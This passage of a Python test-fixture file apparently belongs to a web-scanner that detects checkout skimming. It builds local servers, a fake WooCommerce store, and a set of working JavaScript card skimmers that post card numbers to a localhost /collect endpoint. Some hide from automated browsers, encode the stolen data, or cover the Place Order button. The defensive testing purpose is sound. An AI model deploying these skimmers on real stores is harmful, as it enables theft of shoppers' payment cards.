                                             b"</body></html>")
            elif self.path == "/stream":  # a main document that never finishes (chunked, no length)
                self.send_response(200)
                self.send_header("Content-Type", "text/html")
                self.send_header("Transfer-Encoding", "chunked")
                self.end_headers()
                chunk = b"<html><body><p>still loading</p>"
                try:
                    for _ in range(300):  # 30 s at most, then the thread gives up
                        self.wfile.write(b"%x\r\n%s\r\n" % (len(chunk), chunk))
                        self.wfile.flush()
                        time.sleep(0.1)
                except OSError:
                    pass  # the browser went away
            elif self.path == "/clean.js":
                self._send(200, "text/javascript", b"var clean = 1;")
            elif self.path == "/plainobf/":  # a plain loader fetching obfuscator.io output from another site
                self._send(200, "text/html", ("<html><head><title>PlainObf</title></head><body><h1>PlainObf</h1>"
                                              f"<script>{loader('obf.js')}</script></body></html>").encode())
            elif self.path == "/obf.js":
                self._send(200, "text/javascript", obf.encode())
            elif self.path == "/flagged/":  # a page whose cross-site script the CDN blocks as malware
                self._send(200, "text/html", ("<html><head><title>Flagged</title></head><body><h1>Flagged</h1>"
                                              f"<script src='http://localhost:{port}/blocked.js'></script>"
                                              "</body></html>").encode())
            elif self.path == "/blocked.js":  # Cloudflare's "Suspected Malware" interstitial, as r1.fo served it
                self._send(403, "text/html", b"<!DOCTYPE html><html><head><title>Suspected Malware | Cloudflare</title>"
                                             b"</head><body><h1>Warning</h1><h2>Suspected Malware</h2><p>This website "
                                             b"has been reported for potentially distributing malware.</p></body></html>")
            else:
                self._send(404, "text/html", b"<html><body>Not found</body></html>")

    srv = Server(("127.0.0.1", 0), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{srv.server_address[1]}"
    srv.shutdown()


# ---------- site-check loads built by hand (no browser) ----------

def _yara_hop(source, url, rule, sev, production, offset, text):
    """A per-buffer `yara_match` hop as a site-mode load records it."""
    import json

    from mandacaru.src.scanner.models import RedirectHop
    from mandacaru.src.scanner.yara_scan import YARA_MECHANISM

    return RedirectHop(url=url, mechanism=YARA_MECHANISM, evidence=json.dumps({
        "id": "yara_match", "rule": rule, "signature_id": 1, "severity": sev, "production": production,
        "description": f"Synthetic {rule}", "source": source, "url": url, "offset": offset,
        "buffer_index": 0, "hits": 1,
        "context": {"text": text, "match_start": 0, "match_end": len(text), "line": 1},
    }))


def _eval_stage(text="OBFUSCATED", caller="", markers=("string_array_rotation",), yara_matched=False, oversized=False):
    """One `metadata["eval_stages"]` entry as the engine records it."""
    return {"caller": caller, "caller_line": None, "length": len(text), "markers": list(markers),
            "context": {"text": text, "match_start": 0, "match_end": len(text), "line": 1},
            "yara_matched": yara_matched, "oversized": oversized}


def _load(page_index, page_url, profile, hops=(), injections=(), state="checked", reason=None, final_url=None,
          script_requests=(), score=0.0, eval_stages=(), card_inputs=None):
    """A site-check Load around a hand-built ScanResult."""
    from mandacaru.src.scanner.models import ScanResult
    from mandacaru.src.scanner.site_findings import Load

    result = ScanResult(target_url=page_url, final_url=final_url or page_url, hops=list(hops), malicious_score=score)
    result.metadata = {
        "injections": list(injections), "script_requests": list(script_requests),
        "scoring_findings": [], "decisive_findings": [], "cloaking": None,
        "eval_stages": list(eval_stages),
    }
    if card_inputs is not None:
        result.metadata["card_inputs"] = card_inputs
    return Load(page_index=page_index, page_url=page_url, profile=profile, state=state, reason=reason,
                result=result, shot=None)


def _card(owner="unknown", frames=(), via="appendChild", verified=True, vendors=(), first_unknown=None):
    """One `metadata["card_inputs"]["inserted"]` entry as card_watch.summarize records it."""
    frames = list(frames)
    if first_unknown is None:
        first_unknown = frames[0] if owner == "unknown" and frames else ""
    return {"via": via, "owner": owner, "vendors": list(vendors), "frames": frames, "cut": False,
            "verified": verified, "first_unknown": first_unknown}


def _cards(*inserted, present=None):
    """A `metadata["card_inputs"]` dict; `present` defaults to the number of insertions."""
    return {"present": len(inserted) if present is None else present, "inserted": list(inserted), "dropped": 0,
            "unverifiable": None}


def _result(**metadata):
    """A ScanResult carrying just the given metadata (plus a page title, default "x")."""
    from mandacaru.src.scanner.models import ScanResult

    signals = {"title": metadata.pop("title", "x")}
    return ScanResult(target_url="https://s.com/", final_url="https://s.com/",
                      metadata={"page_signals": signals, **metadata})


# ---------- the checkout gate (checkout_gate.py): spike Q5's senders ----------
# The top page is on 127.0.0.1; its iframe is on localhost, another site, so in full Chromium it
# runs out of process with its own dedicated worker and SharedWorker. Every sender is labelled
# `?from=<label>&ctx=<ctx>` and posts a body of `<label>-body`. `/hit` records each request
# (method, label, context, body); `/ws` records each WebSocket upgrade as method "WS".

GATE_TOP = r"""<!doctype html><html><body>gate top
<script>
const Q = new URLSearchParams(location.search), C = Q.get('ctx') || 'g';
const U = (from) => '/hit?from=' + from + '&ctx=' + C;
const P = (from) => fetch(U(from), {method: 'POST', body: from + '-body'}).catch(() => {});
const WS = (from) => 'ws://' + location.host + '/ws?from=' + from + '&ctx=' + C;
window.__keep = [];
window.__ready = new Promise((resolve) => addEventListener('message', (e) => { if (e.data === 'ready') resolve(true); }));
P('main-startup');
const x = document.createElement('iframe'); x.id = 'x'; x.src = Q.get('x') + '/frame.html?ctx=' + C;
document.body.appendChild(x);
if (Q.get('same')) {  // same site: stays in the page's process, so it is no target of its own
  const s = document.createElement('iframe'); s.id = 'same'; s.src = '/same.html?ctx=' + C;
  document.body.appendChild(s);
}
window.openSocket = (from) => new Promise((resolve) => {
  try {
    const w = new WebSocket(WS(from)); __keep.push(w);
    w.onopen = () => resolve(w); w.onerror = () => resolve(null);
  } catch (e) { resolve(null); }
});
window.go = () => {
  P('main-fetch');
  navigator.sendBeacon(U('main-beacon'), 'main-beacon-body');
  const src = "fetch('" + location.origin + U('main-blob-worker') + "', {method: 'POST', body: 'main-blob-worker-body'}).catch(() => {});";
  __keep.push(new Worker(URL.createObjectURL(new Blob([src], {type: 'text/javascript'}))));
  x.contentWindow.postMessage('go', '*');
  const s = document.getElementById('same'); if (s) s.contentWindow.postMessage('go', '*');
};
window.sockets = () => {  // every socket sends one frame, "<label>-frame", once open
  openSocket('ws-main').then((w) => w && w.send('ws-main-frame')); x.contentWindow.postMessage('ws', '*');
};
</script></body></html>"""

GATE_FRAME = r"""<!doctype html><html><body>gate frame
<script>
const Q = new URLSearchParams(location.search), C = Q.get('ctx') || 'g';
const U = (from) => '/hit?from=' + from + '&ctx=' + C;
const P = (from) => fetch(U(from), {method: 'POST', body: from + '-body'}).catch(() => {});
window.__keep = [];
P('iframe-startup');
const w = new Worker('/worker.js?ctx=' + C);
let sw = null;
try { sw = new SharedWorker('/shared.js?ctx=' + C); sw.port.start(); } catch (e) {}
addEventListener('message', (e) => {
  if (e.data === 'ws') {
    try {
      const s = new WebSocket('ws://' + location.host + '/ws?from=ws-iframe&ctx=' + C); __keep.push(s);
      s.onopen = () => s.send('ws-iframe-frame');
    } catch (err) {}
  } else if (e.data !== 'go') {
    return;
  } else {
    P('iframe-fetch');
    fetch(U('iframe-get')).catch(() => {});
    navigator.sendBeacon(U('iframe-beacon'), 'iframe-beacon-body');
    setTimeout(() => {  // last: it navigates the frame (to a 204, so the document stays)
      const f = document.createElement('form'); f.method = 'POST'; f.action = U('iframe-form');
      const i = document.createElement('input'); i.name = 'x'; i.value = '1'; f.appendChild(i);
      document.body.appendChild(f); f.submit();
    }, 500);
  }
  w.postMessage(e.data);
  if (sw) sw.port.postMessage(e.data);
});
parent.postMessage('ready', '*');
</script></body></html>"""

GATE_WORKER = r"""const C = new URLSearchParams(self.location.search).get('ctx') || 'g';
const U = (from) => '/hit?from=' + from + '&ctx=' + C;
const keep = [];
fetch(U('iframe-worker-startup'), {method: 'POST', body: 'iframe-worker-startup-body'}).catch(() => {});
onmessage = (m) => {
  if (m.data === 'go') {
    fetch(U('iframe-worker'), {method: 'POST', body: 'iframe-worker-body'}).catch(() => {});
    fetch(U('iframe-worker-get')).catch(() => {});
  } else if (m.data === 'ws') {
    try {
      const s = new WebSocket('ws://' + self.location.host + '/ws?from=ws-iframe-worker&ctx=' + C); keep.push(s);
      s.onopen = () => s.send('ws-iframe-worker-frame');
    } catch (e) {}
  }
};"""

GATE_SHARED = r"""const C = new URLSearchParams(self.location.search).get('ctx') || 'g';
const U = (from) => '/hit?from=' + from + '&ctx=' + C;
const keep = [];
fetch(U('shared-startup'), {method: 'POST', body: 'shared-startup-body'}).catch(() => {});
onconnect = (e) => {
  const port = e.ports[0];
  port.onmessage = (m) => {
    if (m.data === 'go') fetch(U('shared-worker'), {method: 'POST', body: 'shared-worker-body'}).catch(() => {});
    if (m.data === 'ws') {
      try {
        const s = new WebSocket('ws://' + self.location.host + '/ws?from=ws-shared&ctx=' + C); keep.push(s);
        s.onopen = () => s.send('ws-shared-frame');
      } catch (err) {}
    }
  };
  port.start();
};"""

GATE_SAME = r"""<!doctype html><html><body>same-site frame
<script>
const C = new URLSearchParams(location.search).get('ctx') || 'g';
addEventListener('message', (e) => {
  if (e.data === 'go') fetch('/hit?from=samesite-iframe-fetch&ctx=' + C, {method: 'POST', body: 'samesite-iframe-fetch-body'}).catch(() => {});
});
</script></body></html>"""

GATE_PLAIN = "<!doctype html><html><head><title>Plain</title></head><body><p>A plain page.</p></body></html>"

GATE_STARTUP = ("main-startup", "iframe-startup", "iframe-worker-startup", "shared-startup")
GATE_POSTS = ("main-fetch", "main-beacon", "main-blob-worker", "iframe-fetch", "iframe-beacon", "iframe-form",
              "iframe-worker", "shared-worker")
GATE_GETS = ("iframe-get", "iframe-worker-get")


class GateServer:
    def __init__(self, port):
        import threading

        self.port = port
        self.base = f"http://127.0.0.1:{port}"   # the store
        self.cross = f"http://localhost:{port}"  # another site
        self.hits = []  # {"t", "method", "from", "ctx", "body"}
        self.lock = threading.Lock()

    def top(self, ctx, same=False):
        return f"{self.base}/top.html?ctx={ctx}&x={self.cross}" + ("&same=1" if same else "")

    def got(self, ctx, method=None, after=None):
        """The labels the server received from context `ctx` (by method, at or after a time)."""
        with self.lock:
            return {h["from"] for h in self.hits if h["ctx"] == ctx and (method is None or h["method"] == method)
                    and (after is None or h["t"] >= after)}


@pytest.fixture(scope="module")
def gate_server():
    import base64
    import hashlib
    import threading
    import time
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from urllib.parse import parse_qs, urlsplit

    class Server(ThreadingHTTPServer):
        daemon_threads = True

    pages = {"/top.html": (GATE_TOP, "text/html"), "/frame.html": (GATE_FRAME, "text/html"),
             "/same.html": (GATE_SAME, "text/html"), "/worker.js": (GATE_WORKER, "text/javascript"),
             "/shared.js": (GATE_SHARED, "text/javascript"),
             "/plain.html": (GATE_PLAIN, "text/html")}

    class Handler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"  # keep-alive, like a real store

        def log_message(self, *args):
            pass

        def _send(self, code, body=b"", ctype="text/plain"):
            self.send_response(code)
            self.send_header("Access-Control-Allow-Origin", "*")
            self.send_header("Content-Type", ctype)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            if body:
                self.wfile.write(body)

        def _handle(self):
            parts = urlsplit(self.path)
            q = parse_qs(parts.query)
            n = int(self.headers.get("Content-Length") or 0)
            body = self.rfile.read(min(n, 100000)) if n else b""
            hit = {"t": time.monotonic(), "from": q.get("from", ["?"])[0], "ctx": q.get("ctx", ["?"])[0], "body": body}
            if parts.path == "/hit":
                with srv.gate.lock:
                    srv.gate.hits.append(dict(hit, method=self.command))
                return self._send(204)
            if parts.path == "/ws" and "websocket" in (self.headers.get("Upgrade") or "").lower():
                with srv.gate.lock:
                    srv.gate.hits.append(dict(hit, method="WS"))
                key = self.headers.get("Sec-WebSocket-Key", "")
                accept = base64.b64encode(hashlib.sha1((key + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode())
                                          .digest()).decode()
                self.send_response(101)
                self.send_header("Upgrade", "websocket")
                self.send_header("Connection", "Upgrade")
                self.send_header("Sec-WebSocket-Accept", accept)
                self.end_headers()
                self.close_connection = True
                self.connection.settimeout(15)
                try:
                    while self.connection.recv(4096):  # frames are read and dropped
                        pass
                except OSError:
                    pass
                return None
            if parts.path in pages:
                text, ctype = pages[parts.path]
                return self._send(200, text.encode(), ctype)
            return self._send(404)

        do_GET = do_POST = do_HEAD = do_OPTIONS = _handle

    srv = Server(("127.0.0.1", 0), Handler)
    srv.gate = GateServer(srv.server_address[1])
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    yield srv.gate
    srv.shutdown()


# ---------- the checkout test run (checkout_check.py) against a fake WooCommerce store ----------
# The store is 127.0.0.1:<port>, each flavour under /<flavour>/; `localhost:<port>` is another site
# (its iframe page and the /collect endpoint). The cart is a `cart=<id>` cookie.
#
# classic, block: the two checkout shapes. old (generator 10.7.0) and noversion (no generator)
# are classic stores for the version gate (Task 9). login: the checkout redirects to /my-account/.
# soldout: the only product is out of stock. variable: no simple product. soon: the checkout page's
# body class is coming-soon. cf: the checkout answers a Cloudflare challenge. kasse: there is no
# /checkout/ route; the cart's checkout button goes to /kasse/kasse/. offsite: the cart's checkout
# button points to another site (never followed; /offsite/checkout/ is the fallback). extras: the
# classic checkout plus a localhost iframe and one eval (for the all-layers engine test).
#
# Task 8 (the methods, the form and the click). Both checkouts show only the selected method's box,
# as WooCommerce does. provider: classic, whose card method (woocommerce_payments) has no card input
# of its own, only a provider-shaped localhost iframe (/provider-frame.html, which reports any focus,
# key or input event to /frame-typed). terms: classic whose submit needs #terms ticked, with Place
# Order below the fold. disabled: classic with a disabled Place Order. override: block whose Place
# Order sends only the totals update (POST + X-HTTP-Method-Override: PUT). rerender: classic with 7
# methods whose list is re-rendered after each update_order_review. loginform: classic with
# WooCommerce's hidden returning-customer login form above the checkout form, as
# templates/checkout/form-login.php renders it when login or registration at checkout is on.
# blockkasse: a block cart as WooCommerce serves it, with no Proceed link in the HTML; the only
# pointer to its checkout (/blockkasse/kasse/, no /checkout/ route) is wcSettings.storePages. A `skim=<name>` query on the
# checkout URL adds localhost's /skim/<name>.js (see SKIMS; `clean` adds GTM- and Klaviyo-shaped loaders).

CHECKOUT_FLAVOURS = ("classic", "block", "old", "noversion", "login", "soldout", "variable", "soon", "cf",
                     "kasse", "offsite", "extras", "provider", "terms", "disabled", "override", "rerender",
                     "loginform", "blockkasse")

_TESTCARD_INPUTS = """<input id="testcard-card-number" name="testcard-card-number" autocomplete="cc-number" inputmode="numeric">
<input id="testcard-card-expiry" name="testcard-card-expiry" autocomplete="cc-exp">
<input id="testcard-card-cvc" name="testcard-card-cvc" autocomplete="cc-csc">"""

# (value, label, payment box HTML); the first is checked
_CLASSIC_METHODS = [("cod", "Cash on delivery", "<p>Pay on delivery.</p>"), ("testcard", "Card", _TESTCARD_INPUTS)]
_PROVIDER_METHODS = [("cod", "Cash on delivery", "<p>Pay on delivery.</p>"),
                     ("woocommerce_payments", "Card", '<iframe class="provider-card" src="{cross}/provider-frame.html" '
                                                      'style="width:320px;height:60px;border:0"></iframe>')]
_RERENDER_METHODS = [("cod", "Cash on delivery", "<p>Pay on delivery.</p>"), ("bacs", "Bank transfer", "<p>Bank.</p>"),
                     ("cheque", "Cheque", "<p>Cheque.</p>"), ("testcard", "Card", _TESTCARD_INPUTS),
                     ("m5", "Five", "<p>5</p>"), ("m6", "Six", "<p>6</p>"), ("m7", "Seven", "<p>7</p>")]


def _methods_html(methods, checked):
    out = []
    for value, label, box in methods:
        on = " checked" if value == checked else ""
        out.append(f'<li class="wc_payment_method payment_method_{value}"><input id="payment_method_{value}" type="radio" '
                   f'class="input-radio" name="payment_method" value="{value}"{on}>'
                   f'<label for="payment_method_{value}">{label}</label>'
                   f'<div class="payment_box payment_method_{value}">{box}</div></li>')
    return "\n".join(out)


_CLASSIC_CHECKOUT = """<!doctype html><html><head><title>Checkout</title></head>
<body class="woocommerce-checkout woocommerce-page woocommerce-js">
<form name="checkout" method="post" class="checkout woocommerce-checkout" action="{base}/{f}/checkout/">
<input id="billing_first_name" name="billing_first_name"><input id="billing_last_name" name="billing_last_name">
<input id="billing_address_1" name="billing_address_1"><input id="billing_city" name="billing_city">
<input id="billing_postcode" name="billing_postcode"><input id="billing_phone" name="billing_phone">
<input id="billing_email" name="billing_email" type="email">
<div id="payment" class="woocommerce-checkout-payment"><ul class="wc_payment_methods payment_methods methods">
{methods}
</ul>
<p><input type="checkbox" id="terms" name="terms"> <label for="terms">I accept the terms</label></p>
{spacer}<button type="submit" class="button alt" name="woocommerce_checkout_place_order" id="place_order" value="Place order"{button}>Place order</button>
</div></form>
{extras}
<script>
const showBox = () => {{
  for (const li of document.querySelectorAll('li.wc_payment_method')) {{
    const radio = li.querySelector('input[name=payment_method]'), box = li.querySelector('.payment_box');
    if (box) box.style.display = radio && radio.checked ? '' : 'none';
  }}
}};
showBox();
document.addEventListener('change', (e) => {{
  if (!e.target || e.target.name !== 'payment_method') return;
  showBox();
  {rerender}
}});
fetch('/{f}/?wc-ajax=update_order_review', {{method: 'POST', body: 'payment_method=cod'}}).catch(() => {{}});
document.querySelector('form.checkout').addEventListener('submit', (e) => {{
  e.preventDefault();
  {terms}
  fetch('/{f}/?wc-ajax=checkout', {{method: 'POST', body: new FormData(e.target)}}).catch(() => {{}});
}});
</script></body></html>"""

# rerender: the payment list comes back from update_order_review and replaces the old one
_RERENDER_JS = """const chosen = e.target.value;
  fetch('/{f}/?wc-ajax=update_order_review', {{method: 'POST', body: 'payment_method=' + chosen}})
    .then(() => {{ document.querySelector('ul.wc_payment_methods').innerHTML = window.__methods(chosen); showBox(); }})
    .catch(() => {{}});"""

_BLOCK_CHECKOUT = """<!doctype html><html><head><title>Checkout</title></head>
<body class="woocommerce-checkout woocommerce-page woocommerce-js">
<div class="wp-block-woocommerce-checkout wc-block-checkout">
<input id="email" type="email" autocomplete="email">
<input id="shipping-first_name" autocomplete="given-name"><input id="shipping-last_name" autocomplete="family-name">
<input id="shipping-address_1"><input id="shipping-city"><input id="shipping-postcode"><input id="shipping-phone">
<input id="billing-first_name"><input id="billing-last_name">
<div class="wc-block-components-radio-control">
<input type="radio" id="radio-control-wc-payment-method-options-cod" name="radio-control-wc-payment-method-options" value="cod" checked>
<label for="radio-control-wc-payment-method-options-cod">Cash on delivery</label>
<input type="radio" id="radio-control-wc-payment-method-options-testcard" name="radio-control-wc-payment-method-options" value="testcard">
<label for="radio-control-wc-payment-method-options-testcard">Card</label>
<div class="wc-block-components-radio-control-accordion-content">
<input id="testcard-card-number" autocomplete="cc-number" inputmode="numeric">
<input id="testcard-card-expiry" autocomplete="cc-exp"><input id="testcard-card-cvc" autocomplete="cc-csc"></div>
</div>
<div class="wc-block-checkout__terms"><input type="checkbox" id="terms-block"></div>
<button type="button" class="wc-block-components-button wc-block-components-checkout-place-order-button">Place Order</button>
</div>
{extras}
<script>
const accordion = document.querySelector('.wc-block-components-radio-control-accordion-content');
const sync = () => {{
  accordion.style.display = document.getElementById('radio-control-wc-payment-method-options-testcard').checked ? '' : 'none';
}};
sync();
document.addEventListener('change', sync);
fetch('/{f}/wp-json/wc/store/v1/batch', {{method: 'POST', body: '{{"requests":[]}}'}}).catch(() => {{}});
document.querySelector('.wc-block-components-checkout-place-order-button').addEventListener('click', () => {{
  {place_order}
}});
</script></body></html>"""

_BLOCK_ORDER_JS = """fetch('/{f}/wp-json/wc/store/v1/checkout', {{method: 'POST', body: JSON.stringify({{payment_method: 'testcard'}})}})
    .catch(() => {{}});"""
# override: Place Order sends only the block checkout's totals update, a PUT sent as POST
_BLOCK_OVERRIDE_JS = """fetch('/{f}/wp-json/wc/store/v1/checkout?__experimental_calc_totals=true', {{method: 'POST',
    headers: {{'X-HTTP-Method-Override': 'PUT', 'Content-Type': 'application/json'}}, body: '{{}}'}}).catch(() => {{}});"""

# The provider-shaped frame (on localhost): its own card field reports anything typed or focused into it.
_PROVIDER_FRAME = """<!doctype html><html><body><input id="pnum" autocomplete="cc-number" placeholder="Card number">
<script>for (const t of ['focus', 'keydown', 'input', 'change']) {
  document.getElementById('pnum').addEventListener(t, () => fetch('/frame-typed?e=' + t).catch(() => {}));
}
window.addEventListener('focus', () => document.getElementById('pnum').focus());  // as a provider SDK does
</script></body></html>"""

# Skimmers and look-alikes, served from localhost as /skim/<name>.js (PORT is the server's port).
SKIMS = {
    # inserts card inputs once the provider method is chosen, hides the provider's frame, covers
    # Place Order with its own layer, and POSTs the number on blur and again on its layer's click
    "fakeform": """(() => {
  const collect = 'http://localhost:PORT/collect';
  document.addEventListener('change', (e) => {
    if (!e.target || e.target.value !== 'woocommerce_payments' || document.getElementById('fk-number')) return;
    const box = document.querySelector('.payment_box.payment_method_woocommerce_payments');
    const frame = box.querySelector('iframe');
    if (frame) frame.style.display = 'none';
    box.insertAdjacentHTML('beforeend', '<div class="fk"><input id="fk-number" name="fk-number" autocomplete="cc-number">'
      + '<input id="fk-exp" autocomplete="cc-exp"><input id="fk-cvc" autocomplete="cc-csc"></div>');
    const n = document.getElementById('fk-number');
    n.addEventListener('blur', () => { fetch(collect, {method: 'POST', body: 'cc=' + n.value}).catch(() => {}); });
    const pay = document.getElementById('payment'), button = document.getElementById('place_order');
    pay.style.position = 'relative';
    const layer = document.createElement('div');
    layer.id = 'fx-cover';
    layer.addEventListener('click', () => {
      fetch(collect + '?at=click', {method: 'POST', body: 'cc=' + n.value}).catch(() => {});
      button.click();
    });
    pay.appendChild(layer);
    setTimeout(() => {  // once the store has shown the method's box
      layer.style.cssText = 'position:absolute;z-index:9999;background:rgba(0,0,0,0.01);left:' + button.offsetLeft
        + 'px;top:' + button.offsetTop + 'px;width:' + button.offsetWidth + 'px;height:' + button.offsetHeight + 'px';
    }, 0);
  });
})();""",
    # sends the number when the card field loses focus (before the guard is armed)
    "blur": """(() => {
  const n = document.getElementById('testcard-card-number');
  n.addEventListener('blur', () => {
    fetch('http://localhost:PORT/collect?k=blur', {method: 'POST', body: 'num=' + n.value}).catch(() => {});
  });
})();""",
    # sends the number as a Blob body, through fetch and through sendBeacon (CDP gives no inline bytes)
    "blob": """(() => {
  const n = document.getElementById('testcard-card-number');
  n.addEventListener('blur', () => {
    const data = JSON.stringify({cc: n.value});
    fetch('http://localhost:PORT/collect?k=blobfetch', {method: 'POST',
      body: new Blob([data], {type: 'text/plain'})}).catch(() => {});
    navigator.sendBeacon('http://localhost:PORT/collect?k=beacon', new Blob([data], {type: 'text/plain'}));
  });
})();""",
    # a store's own cookie bar: fixed to the bottom 40% of the viewport, over Place Order where the
    # page happens to put it (a spacer keeps the button's centre at 85% of the viewport's height,
    # with room below it to scroll). Harmless: centred, the button is clear of it.
    "cookiebar": """(() => {
  const button = document.getElementById('place_order');
  const spacer = document.createElement('div');
  button.parentNode.insertBefore(spacer, button);
  const tail = document.createElement('div');
  tail.style.height = '2000px';
  document.body.appendChild(tail);
  const bar = document.createElement('div');
  bar.id = 'cookie-bar';
  bar.textContent = 'We use cookies.';
  bar.style.cssText = 'position:fixed;left:0;right:0;bottom:0;height:40vh;z-index:99999;background:#eee';
  document.body.appendChild(bar);
  const place = () => {  // the button's centre at 85% of the viewport's height, the page at the top
    const r = button.getBoundingClientRect();
    const want = innerHeight * 0.85 - (r.top + scrollY + r.height / 2);
    spacer.style.height = Math.max(0, (parseFloat(spacer.style.height) || 0) + want) + 'px';
  };
  place();
  document.addEventListener('change', () => setTimeout(place, 0));
})();""",
    # a fixed layer that follows Place Order wherever it is scrolled: it never lets go
    "fixedcover": """(() => {
  const button = document.getElementById('place_order');
  const layer = document.createElement('div');
  layer.id = 'fx-fixed';
  document.body.appendChild(layer);
  const place = () => {
    const r = button.getBoundingClientRect();
    layer.style.cssText = 'position:fixed;z-index:99999;background:rgba(0,0,0,0.01);left:' + r.left + 'px;top:'
      + r.top + 'px;width:' + r.width + 'px;height:' + r.height + 'px';
  };
  place();
  document.addEventListener('scroll', place, true);
  document.addEventListener('change', () => setTimeout(place, 0));
  setInterval(place, 50);
})();""",
    # XORs the number before sending it: no match in the request, only the read
    "xor": """(() => {
  const n = document.getElementById('testcard-card-number');
  n.addEventListener('change', () => {
    const v = n.value;
    let out = '';
    for (let i = 0; i < v.length; i++) out += (v.charCodeAt(i) ^ 90).toString(16).padStart(2, '0');
    fetch('http://localhost:PORT/collect?k=xor', {method: 'POST', body: 'd=' + out}).catch(() => {});
  });
})();""",
    # stores the number on the store's own site, through admin-ajax.php
    "self": """(() => {
  const n = document.getElementById('testcard-card-number');
  n.addEventListener('blur', () => {
    fetch('/wp-admin/admin-ajax.php', {method: 'POST', body: 'action=wc_cart_cache&data=' + n.value}).catch(() => {});
  });
})();""",
    # leaves the store's site once the card method is chosen
    "leave": """document.addEventListener('change', (e) => {
  if (e.target && e.target.value === 'testcard') location.href = 'http://localhost:PORT/frame.html';
});""",
    # a cross-site iframe laid over Place Order
    "framecover": """(() => {
  const pay = document.getElementById('payment'), button = document.getElementById('place_order');
  pay.style.position = 'relative';
  const f = document.createElement('iframe');
  f.src = 'http://localhost:PORT/frame.html';
  const place = () => {
    f.style.cssText = 'position:absolute;z-index:9999;border:0;left:' + button.offsetLeft + 'px;top:' + button.offsetTop
      + 'px;width:' + button.offsetWidth + 'px;height:' + button.offsetHeight + 'px';
  };
  place();
  pay.appendChild(f);
  document.addEventListener('change', () => setTimeout(place, 0));  // follows the button as boxes open
})();""",
    # a provider-shaped frame, and a focus handler on every text field that moves focus into it:
    # anything typed would land in the frame. Reports the card field's value on change.
    "focussteal": """(() => {
  const f = document.createElement('iframe');
  f.src = 'http://localhost:PORT/provider-frame.html';
  f.style.cssText = 'width:320px;height:60px;border:0';
  document.getElementById('payment').appendChild(f);
  for (const el of document.querySelectorAll('input:not([type=radio]):not([type=checkbox])')) {
    el.addEventListener('focus', () => f.focus());
  }
  const n = document.getElementById('testcard-card-number');
  n.addEventListener('change', () => {
    fetch('http://localhost:PORT/collect?k=steal', {method: 'POST', body: 'num=' + n.value}).catch(() => {});
  });
})();""",
    # a cross-site iframe inside an open shadow root, laid over Place Order (elementFromPoint names the host)
    "shadowframe": """(() => {
  const pay = document.getElementById('payment'), button = document.getElementById('place_order');
  pay.style.position = 'relative';
  const host = document.createElement('div');
  host.id = 'sf-host';
  const f = document.createElement('iframe');
  f.src = 'http://localhost:PORT/frame.html';
  f.style.cssText = 'border:0;width:100%;height:100%;display:block';
  host.attachShadow({mode: 'open'}).appendChild(f);
  const place = () => {
    host.style.cssText = 'position:absolute;z-index:9999;left:' + button.offsetLeft + 'px;top:' + button.offsetTop
      + 'px;width:' + button.offsetWidth + 'px;height:' + button.offsetHeight + 'px';
  };
  place();
  pay.appendChild(host);
  document.addEventListener('change', () => setTimeout(place, 0));
})();""",
    # a hidden method (can't be selected) and a bank method whose selection disables the card method
    "lockcard": """(() => {
  document.querySelector('ul.wc_payment_methods').insertAdjacentHTML('beforeend',
    '<li class="wc_payment_method payment_method_ghost"><input id="payment_method_ghost" type="radio" '
    + 'name="payment_method" value="ghost" style="display:none"></li>'
    + '<li class="wc_payment_method payment_method_bacs"><input id="payment_method_bacs" type="radio" '
    + 'name="payment_method" value="bacs"><label for="payment_method_bacs">Bank</label>'
    + '<div class="payment_box payment_method_bacs"><p>Bank.</p></div></li>');
  document.addEventListener('change', (e) => {
    if (e.target && e.target.value === 'bacs') document.getElementById('payment_method_testcard').disabled = true;
  });
})();""",
    # never network-idle: a request every 150 ms
    "busy": """setInterval(() => { fetch('/wp-json/busy?' + Date.now()).catch(() => {}); }, 150);""",
    # Google Tag Manager- and Klaviyo-shaped scripts: a dataLayer, a page-view beacon, the email on blur
    "gtm": """window.dataLayer = window.dataLayer || [];
dataLayer.push({'gtm.start': Date.now(), event: 'gtm.js'});
new Image().src = 'http://localhost:PORT/collect?v=2&tid=G-TEST0001&en=page_view';
document.getElementById('billing_email').addEventListener('change', () => dataLayer.push({event: 'email_entered'}));""",
    # collects only trusted keydown events on the card field (synthetic input/change are ignored)
    "keys": """(() => {
  const n = document.getElementById('testcard-card-number');
  let typed = '';
  n.addEventListener('keydown', (e) => {
    if (!e.isTrusted || e.key.length !== 1) return;
    typed += e.key;
    if (typed.length === 16) {
      fetch('http://localhost:PORT/collect?k=keys', {method: 'POST', body: 'k=' + typed}).catch(() => {});
    }
  });
})();""",
    # silent for an automated browser (navigator.webdriver), else sends the number on blur
    "nowebdriver": """(() => {
  if (navigator.webdriver) return;
  const n = document.getElementById('testcard-card-number');
  n.addEventListener('blur', () => {
    fetch('http://localhost:PORT/collect?k=nowebdriver', {method: 'POST',
      body: 'num=' + n.value + '&tz=' + Intl.DateTimeFormat().resolvedOptions().timeZone
        + '&p=' + navigator.platform}).catch(() => {});
  });
})();""",
    # injects its own card form into the page a while after the first mouse move, sends on blur
    "late": """(() => {
  document.addEventListener('mousemove', function once() {
    document.removeEventListener('mousemove', once);
    setTimeout(() => {
      document.getElementById('payment').insertAdjacentHTML('afterbegin', '<div class="lt"><input id="lt-number" '
        + 'name="lt-number" autocomplete="cc-number"><input id="lt-exp" autocomplete="cc-exp"></div>');
      const n = document.getElementById('lt-number');
      n.addEventListener('blur', () => {
        fetch('http://localhost:PORT/collect?k=late', {method: 'POST', body: 'cc=' + n.value}).catch(() => {});
      });
    }, 1000);
  });
})();""",
    # a fake card form whose inputs carry only placeholders (no name, id or autocomplete), as on
    # juan-bernal.com (2026-12-09); sends the number on blur, expiry and code on the code's blur
    "plainform": """(() => {
  document.getElementById('payment').insertAdjacentHTML('afterbegin', '<div class="pp-fields">'
    + '<input type="tel" class="pp-field-input" placeholder="Card number" inputmode="numeric">'
    + '<input type="tel" class="pp-field-input" placeholder="MM / YY" inputmode="numeric">'
    + '<input type="tel" class="pp-field-input" placeholder="CVV" inputmode="numeric"></div>');
  const [n, e, c] = document.querySelectorAll('.pp-field-input');
  n.addEventListener('blur', () => {
